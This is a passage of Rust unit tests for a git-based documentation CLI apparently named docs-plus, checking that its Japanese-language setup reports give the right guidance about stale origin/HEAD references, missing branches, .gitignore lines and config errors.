    #[test]
    fn stale_origin_head_still_guides_sync_when_local_default_branch_is_missing() {
        // origin/main はあるが、ローカルの main が無い
        let repo = TestRepo::new();
        point_origin_head_at_missing(&repo.clone, "master");
        git(&repo.clone, &["checkout", "-q", "--detach"]);
        git(&repo.clone, &["branch", "-q", "-D", "main"]);
        let r = run(&ov(&repo.clone)).unwrap();
        let out = render(&r);
        assert!(!r.prereqs.ok(), "{out}");
        assert!(
            out.contains("[未] 公開ブランチ main がローカルにありません"),
            "{out}"
        );
        assert!(out.contains("docs-plus sync"), "{out}");
        assert!(out.contains("git remote set-head origin -a"), "{out}");
    }

    #[test]
    fn stale_origin_head_without_default_branch_on_origin_does_not_guide_push() {
        // origin の既定のブランチは trunk になり、origin/main も origin/master も無い
        let repo = TestRepo::new();
        rename_origin_main_to_trunk(&repo.clone);
        point_origin_head_at_missing(&repo.clone, "master");
        let r = run(&ov(&repo.clone)).unwrap();
        let out = render(&r);
        assert!(!r.prereqs.ok(), "{out}");
        assert!(
            out.contains(
                "[未] origin/HEAD が、もう無い origin/master を指したままです。公開ブランチを既定の main にしましたが、origin/main もありません"
            ),
            "{out}"
        );
        assert!(out.contains("git remote set-head origin -a"), "{out}");
        assert!(!out.contains("git push -u origin main"), "{out}");
        assert!(!out.contains("補足:"), "{out}");
    }

    #[test]
    fn stale_origin_head_named_like_the_default_says_default_is_missing_too() {
        // GitHub で main を trunk に変えて fetch --prune したあと。消えたのは既定と同じ名前の main
        let repo = TestRepo::new();
        rename_origin_main_to_trunk(&repo.clone);
        point_origin_head_at_missing(&repo.clone, "main");
        let r = run(&ov(&repo.clone)).unwrap();
        let out = render(&r);
        assert_eq!(r.prereqs.stale_origin_head.as_deref(), Some("main"));
        assert!(
            out.contains(
                "もう無い origin/main を指したままです。既定の公開ブランチも同じ main なので、使えるブランチがありません"
            ),
            "{out}"
        );
        // 消えた名前に戻したとは読めないようにする
        assert!(!out.contains("既定の main にしました"), "{out}");
        assert!(out.contains("git remote set-head origin -a"), "{out}");
        assert!(!out.contains("git push -u origin main"), "{out}");
    }

    #[test]
    fn slash_prefixed_init_line_is_not_the_users_own_gitignore_line() {
        let tmp = tempfile::tempdir().unwrap();
        git(tmp.path(), &["init", "-q", "-b", "main"]);
        git(
            tmp.path(),
            &["remote", "add", "origin", "https://example.invalid/r.git"],
        );
        std::fs::write(
            tmp.path().join(GITIGNORE_FILE),
            format!("/{LOCAL_CONFIG_FILE}\n"),
        )
        .unwrap();
        let r = run(&ov(tmp.path())).unwrap();
        assert_eq!(r.gitignore, GitignoreOutcome::AlreadyPresent);
        assert!(!r.prereqs.own_gitignore);
        let out = render(&r);
        assert!(!out.contains("要る行は"), "{out}");
        assert!(out.contains("のどちらかがあれば（片方だけでも）"), "{out}");
    }

    #[test]
    fn unreadable_shared_config_still_gives_its_public_branch_to_the_report() {
        let repo = TestRepo::new();
        write_cfg(
            &repo.clone,
            CONFIG_FILE,
            "[docs]\ndirz = []\npublic_branch = \"trunk\"\n",
        );
        let r = run(&ov(&repo.clone)).unwrap();
        assert!(r.prereqs.config_error.is_some());
        assert_eq!(r.public_branch, "trunk");
        assert_eq!(r.prereqs.public_branch, "trunk");
        assert_eq!(r.prereqs.branch_from, PublicBranchFrom::SharedConfig);
    }

    #[test]
    fn checkout_from_origin_with_unborn_head_asks_to_move_created_files_aside() {
        // HEAD にコミットが無いが、origin は fetch 済み（コミットはある）。sync も git switch も、
        // init が作った .gitignore・config.toml が GitHub 側と重なると止まる
        let sync = lines_of(&Prereqs {
            local_public: false,
            origin_public: true,
            head_commit: false,
            ..ok_prereqs()
        });
        assert!(
            sync.contains("のどちらかがあれば（片方だけでも）、そのあとの docs-plus sync は"),
            "{sync}"
        );
        assert!(
            pos(&sync, "のどちらかがあれば") < pos(&sync, "docs-plus sync\n"),
            "{sync}"
        );
        for origin_head in [Some("master".to_string()), None] {
            let switch = lines_of(&Prereqs {
                local_public: false,
                origin_public: false,
                head_commit: false,
                origin_branches: vec!["master".into()],
                origin_head,
                ..ok_prereqs()
            });
            assert!(switch.contains("そのあとの git switch -c は"), "{switch}");
            assert!(
                switch.contains("退避してから git switch -c し、もう一度 docs-plus init"),
                "{switch}"
            );
        }
        // 2 つ以上のブランチから選んでもらう道でも同じ
        let choose = lines_of(&Prereqs {
            local_public: false,
            origin_public: false,
            head_commit: false,
            origin_branches: vec!["develop".into(), "master".into()],
            origin_head: None,
            ..ok_prereqs()
        });
        assert!(choose.contains("そのあとの git switch -c は"), "{choose}");
        // HEAD にコミットがあれば、作業ツリーは書き換わらないので案内しない
        let committed = lines_of(&Prereqs {
            local_public: false,
            origin_public: true,
            ..ok_prereqs()
        });
        assert!(!committed.contains("退避"), "{committed}");
    }
}
